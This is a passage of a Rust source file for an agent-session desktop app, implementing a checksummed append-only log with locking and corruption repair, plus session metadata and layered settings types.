//! The append-only log: `[u32 length][u32 crc32][JSON payload]` per record, little endian.
//! `sessions/<id>.log` holds one session's records; `index.log` holds last-write-wins session metadata.

mod coordinator;
mod thread_groups;

use std::cell::RefCell;
use std::collections::{BTreeMap, HashSet};
use std::fs::{self, File, OpenOptions};
use std::io::{self, Read, Seek, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, mpsc};

use serde::de::DeserializeOwned;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};

use crate::event::{Event, Record};

/// Logs, settings and their backups may hold prompts and local credentials.
pub(crate) fn private_file() -> OpenOptions {
    let mut options = OpenOptions::new();
    options.write(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::mode(&mut options, 0o600);
    options
}

/// Never replace a previous recovery copy or follow a left-over temporary symlink.
fn create_sibling(path: &Path, suffix: &str) -> io::Result<(PathBuf, File)> {
    let mut base = path.as_os_str().to_owned();
    base.push(suffix);
    let mut candidate = PathBuf::from(&base);
    let mut number = 0;
    loop {
        match private_file().read(true).create_new(true).open(&candidate) {
            Ok(file) => return Ok((candidate, file)),
            Err(error) if error.kind() == io::ErrorKind::AlreadyExists => {
                number += 1;
                let mut next = base.clone();
                next.push(format!(".{number}"));
                candidate = next.into();
            }
            Err(error) => return Err(error),
        }
    }
}

fn backup(path: &Path, suffix: &str, bytes: &[u8]) -> Result<(), String> {
    let copy = || -> io::Result<()> {
        let (name, mut file) = create_sibling(path, suffix)?;
        if let Err(error) = file.write_all(bytes).and_then(|_| file.sync_all()) {
            drop(file);
            let _ = fs::remove_file(name);
            return Err(error);
        }
        #[cfg(unix)]
        if let Some(parent) = path.parent().filter(|dir| !dir.as_os_str().is_empty()) {
            File::open(parent)?.sync_all()?;
        }
        Ok(())
    };
    copy().map_err(|error| format!("Cannot back up {}: {error}. The original is unchanged. Check available space and permissions, then try again.", path.display()))
}

/// Releases this file's lock when the operation finishes, even if a concurrent
/// process launch has temporarily inherited a duplicate descriptor.
#[must_use]
pub struct Exclusive<'a>(&'a File);

impl Drop for Exclusive<'_> {
    fn drop(&mut self) {
        let _ = self.0.unlock();
        #[cfg(windows)]
        crate::windows::unlock_writers(self.0);
    }
}

/// Lock an already opened file without waiting for another writer.
pub fn exclusive<'a>(file: &'a File, path: &Path) -> Result<Exclusive<'a>, String> {
    file.try_lock().map_err(|error| format!("Cannot lock {}: {error}. Close the other writer and retry.", path.display()))?;
    Ok(Exclusive(file))
}

/// Lock a log against every other writer, one that takes `exclusive` included, while readers go on: on Windows
/// `exclusive` would also keep the window from reading the session a turn writes to.
fn writing<'a>(file: &'a File, path: &Path) -> Result<Exclusive<'a>, String> {
    #[cfg(windows)]
    {
        crate::windows::lock_writers(file).map_err(|error| format!("Cannot lock {}: {error}. Close the other writer and retry.", path.display()))?;
        Ok(Exclusive(file))
    }
    #[cfg(not(windows))]
    exclusive(file, path)
}

/// Length of the file currently at `path`, or None if the open handle no longer points at that file.
/// The caller retains its handle and lock throughout this check.
pub fn current_file_len(file: &File, path: &Path) -> io::Result<Option<u64>> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        let disk = fs::metadata(path)?;
        let open = file.metadata()?;
        Ok(((disk.dev(), disk.ino()) == (open.dev(), open.ino())).then_some(disk.len()))
    }
    #[cfg(windows)]
    {
        // Compare live handles. A replacement can inherit the old file's creation time on Windows.
        let open = same_file::Handle::from_file(file.try_clone()?)?;
        let disk = same_file::Handle::from_path(path)?;
        Ok((disk == open).then_some(disk.as_file().metadata()?.len()))
    }
}

/// One handle and its pending writes. A failed queued write leaves a gap in the sequence,
/// so later writes on that handle must stop, even if the device has space again.
struct LogFile {
    file: File,
    path: PathBuf,
    length: AtomicU64,
    failure: OnceLock<String>,
}

impl LogFile {
    fn ready(&self) -> Result<(), String> {
        self.failure.get().map_or(Ok(()), |error| Err(error.clone()))
    }

    fn lock(&self) -> Result<Exclusive<'_>, String> {
        self.ready()?;
        let guard = writing(&self.file, &self.path)?;
        self.check_current()?;
        Ok(guard)
    }

    fn check_current(&self) -> Result<(), String> {
        // A second instance may already have appended or replaced the index. In the
        // latter case the old descriptor would still accept writes to the unlinked file.
        let inspect = |error| format!("Cannot check {}: {error}. Reopen the session before saving.", self.path.display());
        if current_file_len(&self.file, &self.path).map_err(inspect)? != Some(self.length.load(Ordering::Relaxed)) {
            return Err(format!("{} changed elsewhere. Reopen Agent to load the latest data before saving.", self.path.display()));
        }
        Ok(())
    }

    fn append(&self, bytes: &[u8]) -> Result<(), String> {
        self.append_with(bytes, || Ok(()))
    }

    /// Keep the index lock until a related settings write succeeds. A write error
    /// can then roll back just this append without discarding another writer's work.
    fn append_with(&self, bytes: &[u8], commit: impl FnOnce() -> Result<(), String>) -> Result<(), String> {
        let _guard = self.lock()?;
        let mut file = &self.file;
        let end = io::SeekFrom::Start(self.length.load(Ordering::Relaxed));
        let append =
            file.seek(end).and_then(|_| file.write_all(bytes)).map_err(|error| format!("Cannot append to {}: {error}. Check disk space and permissions before retrying.", self.path.display()));
        if let Err(error) = append.and_then(|_| commit()) {
            let prefix = self.length.load(Ordering::Relaxed);
            if let Err(rollback) = self.file.set_len(prefix) {
                let message = format!("{error} Rollback of {} failed: {rollback}. Check disk space and reopen Agent to recover the log.", self.path.display());
                let _ = self.failure.set(message.clone());
                return Err(message);
            }
            return Err(format!("{error} Earlier records are intact."));
        }
        self.length.fetch_add(bytes.len() as u64, Ordering::Relaxed);
        Ok(())
    }

    fn sync(&self) -> Result<(), String> {
        let _guard = self.lock()?;
        self.file.sync_data().map_err(|error| format!("Cannot sync {}: {error}. Check disk space and permissions before retrying.", self.path.display()))?;
        // A non-cooperating writer can rename the file while the device is flushing it.
        self.check_current()
    }

    fn queued(&self, result: Result<(), String>) {
        if let Err(error) = result
            && self.failure.set(error.clone()).is_ok()
        {
            eprintln!("ade: {error}");
        }
    }
}

pub struct Log {
    file: Arc<LogFile>,
    /// Payloads with a valid checksum that this build cannot deserialize: records of a newer ADE, kept in the file.
    unknown: Vec<Unknown>,
}

struct Unknown {
    /// Number of readable records before this one. Index records use last-write-wins semantics.
    before: usize,
    bytes: Vec<u8>,
}

impl Log {
    /// Opens or creates the log at `path` with every whole record in it. A torn or corrupt record, and anything after
    /// it, is cut off the file after a copy to `<path>.corrupt`: a corrupt length field mid-file looks like a torn tail.
    pub fn open<T: DeserializeOwned>(path: &Path) -> Result<(Log, Vec<T>), String> {
        Self::open_checked(path, |_, _| Ok(()))
    }

    /// Validate under the same lock as repair. An incompatible history may have a trailer this version cannot parse.
    fn open_checked<T: DeserializeOwned>(path: &Path, validate: impl FnOnce(&[T], &[Unknown]) -> Result<(), String>) -> Result<(Log, Vec<T>), String> {
        wait_for_writer()?;
        if let Some(dir) = path.parent() {
            fs::create_dir_all(dir).map_err(|error| format!("Cannot create {}: {error}", dir.display()))?;
        }
        // Not for appending: Windows lets such a handle add bytes but never cut a torn record off.
        let file = private_file().read(true).create(true).truncate(false).open(path).map_err(|error| format!("Cannot open {}: {error}", path.display()))?;
        let guard = writing(&file, path)?;
        let mut bytes = Vec::new();
        (&file).read_to_end(&mut bytes).map_err(|error| format!("Cannot read {}: {error}", path.display()))?;
        let (records, unknown, whole) = parse(&bytes);
        validate(&records, &unknown)?;
        if whole < bytes.len() {
            // There is no magic number. Without a verified frame, a new file format is
            // indistinguishable from a damaged first write. Do not repair it in place.
            if whole == 0 && !frame(&bytes).and_then(|(first, _)| frame(&bytes[8 + first.len()..])).is_some_and(|(_, valid)| valid) {
                return Err(format!("Unrecognized or incomplete log {}. The file is unchanged. Open it with a compatible Agent or restore a backup.", path.display()));
            }
            backup(path, ".corrupt", &bytes)?;
            file.set_len(whole as u64).map_err(|error| format!("Cannot truncate {}: {error}", path.display()))?;
            file.sync_all().map_err(|error| format!("Cannot sync repaired log {}: {error}. A recovery copy is available next to it.", path.display()))?;
        }
        drop(guard);
        let file = LogFile { file, path: path.into(), length: AtomicU64::new(whole as u64), failure: OnceLock::new() };
        Ok((Log { file: Arc::new(file), unknown }, records))
    }

    /// Appends `records` in one write.
    pub fn append<T: Serialize>(&mut self, records: &[T]) -> Result<(), String> {
        if Arc::strong_count(&self.file) > 1 {
            wait_for_writer()?;
        }
        self.file.append(&framed(&payloads(records)?))
    }

    /// Hands `records` to the writer thread. Call `sync` at a turn boundary to confirm the writes.
    pub fn append_queued<T: Serialize>(&self, records: &[T]) -> Result<(), String> {
        self.file.ready()?;
        writer().send(Queued::Append(self.file.clone(), framed(&payloads(records)?))).map_err(|_| "The log writer stopped. Reopen Agent to resume saving.".into())
    }

    /// Syncs the file on the writer thread once the writes queued before it are in.
    pub fn sync_queued(&self) {
        if writer().send(Queued::Sync(self.file.clone())).is_err() {
            self.file.queued(Err("The log writer stopped. Reopen Agent to resume saving.".into()));
        }
    }

    /// Acknowledges every prior queued write, including any failure reported by the writer.
    pub fn sync(&self) -> Result<(), String> {
        // Do the flush in the same queue as appends. Another thread can enqueue more data during a turn boundary.
        let (done, result) = mpsc::channel();
        let stopped = "The log writer stopped. Reopen Agent before saving.";
        writer().send(Queued::Confirm(self.file.clone(), done)).map_err(|_| stopped)?;
        result.recv().map_err(|_| stopped)?
    }
}

fn payloads<T: Serialize>(records: &[T]) -> Result<Vec<Vec<u8>>, String> {
    records.iter().map(|record| serde_json::to_vec(record).map_err(|error| error.to_string())).collect()
}

fn framed<'a>(payloads: impl IntoIterator<Item = &'a Vec<u8>>) -> Vec<u8> {
    let mut bytes = Vec::new();
    for payload in payloads {
        bytes.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        bytes.extend_from_slice(&crc32fast::hash(payload).to_le_bytes());
        bytes.extend_from_slice(payload);
    }
    bytes
}

enum Queued {
    Append(Arc<LogFile>, Vec<u8>),
    Sync(Arc<LogFile>),
    Confirm(Arc<LogFile>, mpsc::Sender<Result<(), String>>),
    Settled(mpsc::Sender<()>),
}

static WRITER: OnceLock<mpsc::Sender<Queued>> = OnceLock::new();

/// One thread writes every queued log, so each file's writes stay in order and a streamed batch's write leaves the
/// frame: it was 4.6% of the stream bench's main thread.
fn writer() -> &'static mpsc::Sender<Queued> {
    WRITER.get_or_init(|| {
        let (sender, writes) = mpsc::channel();
        std::thread::Builder::new()
            .name("ade-log-writer".into())
            .spawn(move || {
                for write in writes {
                    match write {
                        Queued::Append(file, bytes) => file.queued(file.append(&bytes)),
                        Queued::Sync(file) => file.queued(file.sync()),
                        Queued::Confirm(file, done) => {
                            let _ = done.send(file.sync());
                        }
                        Queued::Settled(done) => {
                            let _ = done.send(());
                        }
                    }
                }
            })
            .expect("the log writer thread starts");
        sender
    })
}

/// Waits until every write and sync queued so far is done, so a read of a log sees them.
pub fn settle() {
    if let Err(error) = wait_for_writer() {
        eprintln!("ade: {error}");
    }
}

fn wait_for_writer() -> Result<(), String> {
    let Some(writer) = WRITER.get() else { return Ok(()) };
    let (done, settled) = mpsc::channel();
    let stopped = "The log writer stopped. Reopen Agent before saving.";
    writer.send(Queued::Settled(done)).map_err(|_| stopped)?;
    settled.recv().map_err(|_| stopped.into())
}

/// A frame's payload and whether its checksum verifies.
fn frame(bytes: &[u8]) -> Option<(&[u8], bool)> {
    let length = u32::from_le_bytes(bytes.get(..4)?.try_into().ok()?) as usize;
    let crc = u32::from_le_bytes(bytes.get(4..8)?.try_into().ok()?);
    let payload = bytes.get(8..)?.get(..length)?;
    Some((payload, crc32fast::hash(payload) == crc))
}

/// The records that read whole, the whole ones this build cannot deserialize, and the byte length they span.
fn parse<T: DeserializeOwned>(bytes: &[u8]) -> (Vec<T>, Vec<Unknown>, usize) {
    let mut records = Vec::new();
    let mut unknown = Vec::new();
    let mut at = 0;
    while let Some((payload, true)) = frame(&bytes[at..]) {
        match serde_json::from_slice(payload) {
            Ok(record) => records.push(record),
            Err(_) => unknown.push(Unknown { before: records.len(), bytes: payload.to_vec() }),
        }
        at += 8 + payload.len();
    }
    (records, unknown, at)
}

/// Each session under `root` whose prompts or replies hold `query`, case aside, with the first line that does. A scan of
/// every `sessions/<id>.log`, read only: its cost is in "Baseline" of `plans/ade.md`. `journals` are the sessions whose
/// messages the Agent CLI keeps, each with its file (`cli_journal`).
pub fn search_sessions(root: &Path, journals: &[(String, PathBuf)], query: &str) -> Vec<(String, String)> {
    settle();
    let query = query.trim().to_lowercase();
    let mut hits = Vec::new();
    if query.is_empty() {
        return hits;
    }
    let logs = fs::read_dir(root.join("sessions"));
    for entry in logs.into_iter().flatten().flatten() {
        let path = entry.path();
        let Some(id) = path.file_name().and_then(|name| name.to_str()?.strip_suffix(".log")) else { continue };
        // A session deleted during the scan is no longer there to find.
        let Ok(bytes) = fs::read(&path) else { continue };
        if let Some(line) = first_line_holding(&crate::event::retire(parse::<Record>(&bytes).0), &query) {
            hits.push((id.to_string(), line));
        }
    }
    for (id, path) in journals {
        if !hits.iter().any(|(found, _)| found == id)
            && let Ok(said) = crate::cli_journal::said(path)
            && let Some(line) = first_line_holding(&said, &query)
        {
            hits.push((id.clone(), line));
        }
    }
    hits
}

/// A reply streams as many `AgentText` records, so they are joined before the match: a word may span two.
fn first_line_holding(records: &[Record], query: &str) -> Option<String> {
    let holding = |text: &str| text.lines().find(|line| line.to_lowercase().contains(query)).map(|line| line.trim().to_string());
    let mut reply = String::new();
    for record in records {
        if let Event::AgentText { text } = &record.event {
            reply.push_str(text);
            continue;
        }
        if let Some(line) = holding(&reply) {
            return Some(line);
        }
        reply.clear();
        if let Event::User { text, .. } = &record.event
            && let Some(line) = holding(text)
        {
            return Some(line);
        }
    }
    holding(&reply)
}

/// A session as the index knows it: enough to list it and to start its agent again.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
pub struct SessionMeta {
    #[serde(default)]
    pub id: String,
    #[serde(default)]
    pub cwd: String,
    /// The directory the session was started for, when its `cwd` is a worktree made for it; the sidebar groups by it.
    #[serde(default)]
    pub project: String,
    /// The command line that starts the agent, `agent acp` by default.
    #[serde(default)]
    pub command: Vec<String>,
    /// The server started with --no-session. Only the in-memory overlay may hold this session.
    #[serde(skip)]
    pub private: bool,
    /// The agent's own session id, empty until its first start.
    #[serde(default)]
    pub agent_session: String,
    #[serde(default)]
    pub title: String,
    #[serde(default)]
    pub updated: u64,
    #[serde(default)]
    pub section: Section,
    #[serde(default)]
    pub archived: bool,
    /// A turn ended while the session was not shown.
    #[serde(default)]
    pub unread: bool,
    /// The last turn ended in an error.
    #[serde(default)]
    pub failed: bool,
    /// A turn runs; still set at start, it names a turn a quit or crash cut off (mechanic 8).
    #[serde(default)]
    pub working: bool,
    /// Hibernated: the agent process was released and resumes on the next prompt (mechanic 7).
    #[serde(default)]
    pub asleep: bool,
    /// The composer's text while the session is not shown.
    #[serde(default)]
    pub draft: String,
    /// Attachment paths kept with the unsent prompt.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub draft_attachments: Vec<String>,
    /// The bounded setup log for the session's worktree.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub worktree_setup: Vec<String>,
    /// Drafts put aside with the stash, newest last.
    #[serde(default)]
    pub stash: Vec<String>,
    /// When its last turn started or ended. `updated` moves with less, such as an agent that wakes for a visit.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub worked: u64,
    /// When it was last moved by hand. `order` also shifts when another session lands beside it.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub placed: u64,
    /// Place in its sidebar section after a drag; sessions without one sort by `updated`.
    #[serde(default)]
    pub order: Option<i64>,
    /// The `seq` the thread showed when it was last left, for the "new since your last visit" line.
    #[serde(default)]
    pub seen: Option<u64>,
    /// The session that started this one; empty for a session the user started.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub parent: String,
    /// The loosest permission mode the session may run in: its parent's when it was started.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub max_mode: String,
    /// The next prompt starts a new agent session and carries the history before it (mechanic 16): after a rewind or
    /// a switch to another agent.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub handoff: bool,
    /// The session this one was forked from, or opened as a side chat of; it reports back to none.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub forked_from: String,
    /// A side chat: a copy of `forked_from` beside it, in the same folder.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub side: bool,
    /// A coordinator: it starts crew sessions, its children, and keeps its files in `Store::coordinator_dir`.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub coordinator: bool,
    /// The pull request the session sleeps on; None when it waits on nothing.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub wake: Option<crate::wake::Wake>,
    /// When the session last pushed its branch: of the sessions watching one branch, the last to push gets its events.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub pushed: u64,
    /// Repository and branch of the confirmed push, independent of the current checkout.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pushed_ref: Option<(String, String)>,
    /// The pull requests and issues linked to the session, each `pr` or `issue` and its number.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub links: Vec<(String, u64)>,
    /// The account of its agent the session runs under; empty for the agent's own config directory.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub account: String,
    /// The bot that owns the session (`bots::Bot`); empty for one without a bot.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub bot: String,
    /// How the bot's last answer or question in it starts, for the bot's row in the sidebar.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub said: String,
    /// Keep fields from a newer window when a rename or a draft rewrites this entry.
    #[serde(flatten)]
    pub extra: Map<String, Value>,
}

fn is_zero(value: &u64) -> bool {
    *value == 0
}

impl SessionMeta {
    /// The transport is known before it has reported a working directory.
    /// An unavailable remote workspace must not fall through to local files.
    pub fn remote_host(&self) -> Option<&str> {
        if !crate::agents::attaches(&self.command) {
            return None;
        }
        crate::agents::attach::host(&self.command)
    }

    /// A relay reports a directory on the other computer. Only the session
    /// transport may interpret it, even when the same path exists here.
    pub fn remote_cwd(&self) -> Option<&str> {
        self.remote_host()?;
        self.extra.get("remote_cwd")?.as_str()
    }

    /// Keep a private local scratch folder for a session discovered on another
    /// host. Older window records put its directory in cwd with no project.
    /// No filesystem operation during index loading, even for an old id.
    pub fn separate_remote_cwd(&mut self, root: &Path) {
        if !self.project.is_empty() || self.agent_session.is_empty() || !crate::agents::attaches(&self.command) || crate::agents::attach::host(&self.command).is_none() {
            return;
        }
        let scratch = crate::workspace::scratch_root(root);
        let id = self.id.as_str();
        let folder = if !id.is_empty() && id.bytes().all(|c| c.is_ascii_alphanumeric() || matches!(c, b'-' | b'_')) { scratch.join(id) } else { scratch.join("unavailable-remote-folder") };
        let old = std::mem::replace(&mut self.cwd, folder.to_string_lossy().into_owned());
        self.extra.entry("remote_cwd").or_insert_with(|| Value::String(old));
        self.project = scratch.to_string_lossy().into_owned();
    }

    pub fn project(&self) -> &str {
        if self.project.is_empty() { &self.cwd } else { &self.project }
    }
}

/// The sidebar section a session was put in; Working is not stored, it follows the status.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "specta", derive(specta::Type))]
#[serde(rename_all = "snake_case")]
pub enum Section {
    #[default]
    Active,
    Pinned,
    Settled,
    Snoozed,
}

/// Which tool calls the thread shows: every one, only failed ones, none, or none and no thoughts or plan either.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "specta", derive(specta::Type))]
#[serde(rename_all = "snake_case")]
pub enum ToolCalls {
    #[default]
    All,
    Failed,
    None,
    Zen,
}

/// Every setting, as the one lookup resolves it: see `resolve`. The keys are the same in each layer, so
/// `settings.json` can set `worktree.branchPrefix` and `agent.json` can set `hibernate_minutes`.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Settings {
    #[serde(default, rename = "defaultThreadEnvMode")]
    pub default_thread_env_mode: ThreadEnvMode,
    #[serde(default, rename = "newWorktreesStartFromOrigin")]
    pub new_worktrees_start_from_origin: bool,
    #[serde(default, rename = "worktreesDirectory")]
    pub worktrees_directory: String,
    #[serde(default, rename = "previousWorktreesDirectories")]
    pub previous_worktrees_directories: Vec<String>,
    /// Mechanic 8: reopen the sessions a quit cut off mid-turn and tell each to resume.
    #[serde(default)]
    pub resume_on_start: bool,
    /// Allow owner-requested previews of a remote session's loopback web server.
    #[serde(default = "default_true", rename = "enablePreviewTunnel")]
    pub enable_preview_tunnel: bool,
    /// A new agent session gets the tools of the browser it shares with the user, and Claude Code the user's Chrome
    /// where it is detected. A project may say otherwise.
    #[serde(default = "default_true", rename = "enableAgentBrowserAccess")]
    pub enable_agent_browser_access: bool,
    /// Ask compatible providers for a tool-free prediction after the user finishes a turn.
    #[serde(default = "default_true", rename = "promptSuggestionsEnabled")]
    pub prompt_suggestions_enabled: bool,
    #[serde(default)]
    pub tool_calls: ToolCalls,
    /// Mechanic 7: a done session that is not shown releases its agent after this long, 1 to 1440.
    #[serde(default = "default_hibernate_minutes")]
    pub hibernate_minutes: u64,
    /// Mechanic 16: the history in tokens a new agent session gets after a rewind, fork or switch of agent, 1,024 to 64,000.
    #[serde(default = "default_handoff_tokens")]
    pub handoff_tokens: u64,
    /// Enter sends and shift-enter breaks the line; when false, `mod+enter` sends and Enter breaks the line.
    #[serde(default = "default_true")]
    pub enter_sends: bool,
    /// The language of the window's text.
    #[serde(default)]
    pub language: Language,
    /// Project directories listed under "Hidden projects" instead of with the others.
    #[serde(default)]
    pub hidden_projects: Vec<String>,
    /// Project directories listed first.
    #[serde(default)]
    pub pinned_projects: Vec<String>,
    /// Skill names left out of the composer's `/` and `$` menus.
    #[serde(default)]
    pub hidden_skills: Vec<String>,
    /// Models starred in the model menu, each `<agent>/<model id>`, such as `Codex/gpt-6-luna`.
    #[serde(default)]
    pub favorite_models: Vec<String>,
    #[serde(default)]
    pub scripts: Scripts,
    #[serde(default)]
    pub worktree: WorktreeDefaults,
    #[serde(default)]
    pub notifications: Notifications,
    /// The computer stays awake while a turn runs.
    #[serde(default = "default_true")]
    pub keep_awake: bool,
    /// Closing the window hides it, and jobs, routines and channels go on.
    #[serde(default)]
    pub run_in_background: bool,
    /// The thread details card over the chat's top right.
    #[serde(default = "default_true")]
    pub thread_details: bool,
    /// Sidebar filters saved as views.
    #[serde(default)]
    pub views: Vec<Filter>,
    /// What a session waiting on its pull request does with each kind of event.
    #[serde(default)]
    pub wake: crate::wake::Reactions,
    /// A sidebar row with a pull request shows it as a card under the title, or stays one row.
    #[serde(default)]
    pub sidebar_card: CardStyle,
    /// Per agent, by its name in `agents::KNOWN`: its command line, variables, accounts and the mode a session starts in.
    #[serde(default)]
    pub agents: BTreeMap<String, AgentSettings>,
    /// MCP servers every agent session gets, each in ACP's `McpServer` shape.
    #[serde(default)]
    pub mcp_servers: Vec<Value>,
    /// Variables every agent gets, a project's over the device's.
    #[serde(default)]
    pub env: BTreeMap<String, String>,
    /// Light or dark, or as the system is; an imported theme brings its own.
    #[serde(default)]
    pub appearance: Appearance,
    /// An imported theme's name in `~/.agents/app/themes`; empty is ADE's own.
    #[serde(default)]
    pub theme: String,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Appearance {
    #[default]
    System,
    Light,
    Dark,
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct AgentSettings {
    /// Replaces the agent's command line when not empty.
    pub command: Vec<String>,
    /// Added after the command line.
    pub args: Vec<String>,
    pub env: BTreeMap<String, String>,
    /// The permission mode a new session starts in; empty keeps the agent's own.
    pub mode: String,
    /// `#rrggbb` for the agent's name in the sidebar; empty keeps the muted text color.
    pub accent: String,
    /// The accounts, each with its own config directory, `agents::account_dir`.
    pub accounts: Vec<String>,
    /// The account a new session starts under; empty uses the agent's own config directory.
    pub account: String,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Language {
    #[default]
    English,
    Polish,
}

impl Language {
    pub fn code(self) -> &'static str {
        match self {
            Language::English => "en",
            Language::Polish => "pl",
        }
    }
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CardStyle {
    #[default]
    Row,
    PullRequest,
}

/// The sidebar's filter chips; `None` lets every session through.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Filter {
    /// A status chip's label, such as "Needs you".
    pub status: Option<String>,
    /// The agent's program name, such as `codex`.
    pub agent: Option<String>,
    /// The project directory.
    pub project: Option<String>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum NotificationMode {
    Off,
    Notifications,
    Sound,
    NotificationsAndSound,
}

/// System notifications per category, each with its sound, and the projects that post none. Flat keys: a nested
/// category object would lose its sound's default when a layer sets only its switch.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(default, rename_all = "camelCase")]
pub struct Notifications {
    pub notification_mode: NotificationMode,
    pub in_app_notifications_enabled: bool,
    pub finished: bool,
    pub needs_you: bool,
    /// A system sound's name (`Glass`) or a sound file's path; empty plays none.
    pub finished_sound: String,
    pub needs_you_sound: String,
    pub muted_projects: Vec<String>,
}

impl Default for Notifications {
    fn default() -> Notifications {
        // A name from each OS's own sounds: see `crate::sound`.
        let (finished, needs_you) = if cfg!(windows) {
            ("Windows Notify System Generic", "Windows Notify Messaging")
        } else if cfg!(target_os = "linux") {
            ("complete", "message-new-instant")
        } else {
            ("Glass", "Funk")
        };
        Notifications {
            notification_mode: NotificationMode::Off,
            in_app_notifications_enabled: false,
            finished: true,
            needs_you: true,
            finished_sound: finished.into(),
            needs_you_sound: needs_you.into(),
            muted_projects: Vec::new(),
        }
    }
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Scripts {
    pub setup: String,
    pub cleanup: String,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(default, rename_all = "camelCase")]
pub struct WorktreeDefaults {
    /// Paths relative to the repo root, linked into each worktree instead of copied: `node_modules`, caches.
    pub shared: Vec<String>,
    pub branch_prefix: String,
    pub branch_naming_mode: BranchNamingMode,
    pub branch_name_prefix: String,
    pub branch_name_instructions: String,
    /// Serialized as null when unset, so the settings page finds the key in the defaults.
    pub start_from: Option<String>,
    /// Directories a new worktree checks out, in git's cone mode; empty checks out everything.
    pub sparse: Vec<String>,
    /// Project-relative repositories initially selected for a multi-repository workspace.
    pub repositories: Option<Vec<String>>,
    pub submodules: Submodules,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum BranchNamingMode {
    #[default]
    Manual,
    Static,
    Semantic,
    Custom,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum ThreadEnvMode {
    #[default]
    Local,
    Worktree,
}

impl Default for WorktreeDefaults {
    fn default() -> WorktreeDefaults {
        WorktreeDefaults {
            shared: Vec::new(),
            branch_prefix: "ade/".into(),
            branch_naming_mode: BranchNamingMode::Manual,
            branch_name_prefix: "t3".into(),
            branch_name_instructions: String::new(),
            start_from: None,
            sparse: Vec::new(),
            repositories: None,
            submodules: Submodules::None,
        }
    }
}

/// What a new worktree does with the repo's submodules. `None` leaves them uninitialized, as `git worktree add` does.
#[derive(Clone, Copy, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Submodules {
    #[default]
    None,
    Init,
    Recursive,
}

fn default_true() -> bool {
    true
}

fn default_handoff_tokens() -> u64 {
    crate::event::HANDOFF_BUDGET as u64
}

fn default_hibernate_minutes() -> u64 {
    30
}

impl Default for Settings {
    fn default() -> Settings {
        resolve(&[]).expect("the defaults deserialize")
    }
}

impl Settings {
    /// Operator cap in tokens. The portable history importer applies a separate byte ceiling.
    pub fn handoff_budget(&self) -> usize {
        let configured = std::env::var("T3CODE_CONTEXT_HANDOFF_TOKEN_CAP").ok().and_then(|value| value.trim().parse::<u64>().ok());
        configured.unwrap_or(self.handoff_tokens).clamp(1_024, 64_000) as usize
    }

    pub fn hibernate_after(&self) -> std::time::Duration {
        std::time::Duration::from_secs(self.hibernate_minutes.clamp(1, 1440) * 60)
    }
}

/// The one settings lookup: each key from the first layer that sets it, else its default. The layers go project
/// override, `settings.json`, the repo's `agent.json`; objects are looked up key by key, so a layer that sets
/// `worktree.branchPrefix` leaves `worktree.shared` to the next one.
pub fn resolve(layers: &[&Value]) -> Result<Settings, String> {
    resolve_managed(&Value::Null, layers)
}

/// Locked objects replace the whole value. Lower layers cannot supply omitted fields.
fn resolve_managed(policy: &Value, layers: &[&Value]) -> Result<Settings, String> {
    let mut merged = Value::Object(Map::new());
    for layer in layers {
        fill(&mut merged, layer);
    }
    if let Some(keys) = policy.as_object() {
        for (key, value) in keys {
            merged[key] = value.clone();
        }
    }
    serde_json::from_value(merged).map_err(|error| error.to_string())
}

/// Adds the keys of `layer` that `into` does not set yet.
fn fill(into: &mut Value, layer: &Value) {
    let (Value::Object(into), Value::Object(layer)) = (into, layer) else { return };
    for (key, value) in layer {
        match into.get_mut(key) {
            Some(set) => fill(set, value),
            None => {
                into.insert(key.clone(), value.clone());
            }
        }
    }
}

/// The keys whose value differs between `before` and `after`, with their value in `after`.
fn changed(before: &Value, after: &Value) -> Option<Value> {
